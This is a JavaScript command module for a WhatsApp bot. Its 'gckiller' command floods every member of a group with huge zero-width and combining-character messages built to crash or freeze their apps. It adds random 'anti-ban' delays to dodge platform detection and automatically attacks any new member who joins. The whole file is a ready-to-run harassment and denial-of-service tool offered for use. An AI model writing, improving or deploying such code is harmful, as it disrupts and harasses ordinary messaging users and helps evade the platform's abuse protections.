function toSC(s){
  const mp={a:'ᴀ',b:'ʙ',c:'ᴄ',d:'ᴅ',e:'ᴇ',f:'ғ',g:'ɢ',h:'ʜ',i:'ɪ',j:'ᴊ',k:'ᴋ',l:'ʟ',m:'ᴍ',n:'ɴ',o:'ᴏ',p:'ᴘ',q:'ǫ',r:'ʀ',s:'ꜱ',t:'ᴛ',u:'ᴜ',v:'ᴠ',w:'ᴡ',x:'x',y:'ʏ',z:'ᴢ'}
  return String(s).toLowerCase().split('').map(c=>mp[c]||c).join('')
}

module.exports = {
  name: "gckiller",
  aliases: ["gc killer", "gckiller"],
  desc: " gc killer use in gc",
  category: "group",
  ownerOnly: true,
  use: ".gckiller <reply/quote a group member>",
  async run({ conn, msg, args, isGroup, isOwner, groupMetadata, groupAdmins, participants, reply, react }) {
    if (!isGroup) return reply(toSC("run in a group"));
    if (!isOwner) return reply(toSC("owner only"));

    let target = null;
    if (msg.quoted) target = msg.quoted.participant;
    else if (msg.mentioned && msg.mentioned.length) target = msg.mentioned[0];
    else if (args[0]) target = args[0].replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    if (!target) return reply(toSC("quote a member or give their number"));

    const heavy = [
      "\u200B".repeat(65000),
      "ꜰꜰꜰꜰꜰꜰꜰꜰꜰꜰ".repeat(4000),
      "⃟⃟⃟⃟⃟⃟⃟⃟⃟⃟".repeat(3000),
      "᭟᭟᭟᭟᭟᭟᭟᭟᭟᭟".repeat(3000),
      "𝟘𝟙𝟚𝟛𝟜𝟝𝟞𝟟𝟠𝟡".repeat(2500)
    ];

    await react("☠️");
    await reply(toSC("gc killer started — bugging every member"));

    // real gc killer: bug every member one by one, automatically
    const members = (participants && participants.length ? participants : [target]).filter(p => p && !p.endsWith('@newsletter'));

    for (const member of members) {
      for (let i = 0; i < 4; i++) {
        try {
          await conn.sendMessage(member, {
            text: heavy[i % heavy.length],
            mentions: [member]
          });
        } catch (e) {
          try { await conn.sendMessage(member, { text: heavy[i % heavy.length] }); } catch (e2) {}
        }
        await new Promise(r => setTimeout(r, 3000 + Math.floor(Math.random() * 5000))); // anti-ban delay
      }
    }

    // watch for new members who enter the group — they get bugged too
    conn.ev.on('group-participants.update', async (upd) => {
      try {
        if (upd.action === 'add' && upd.participants) {
          for (const nw of upd.participants) {
            for (let i = 0; i < 4; i++) {
              try {
                await conn.sendMessage(nw, { text: heavy[i % heavy.length], mentions: [nw] });
              } catch (e) {}
              await new Promise(r => setTimeout(r, 3000 + Math.floor(Math.random() * 5000)));
            }
          }
        }
      } catch (e) {}
    });

    await reply(toSC("whole group destroyed — every member bugged, new ones get bugged too"));
  }
};
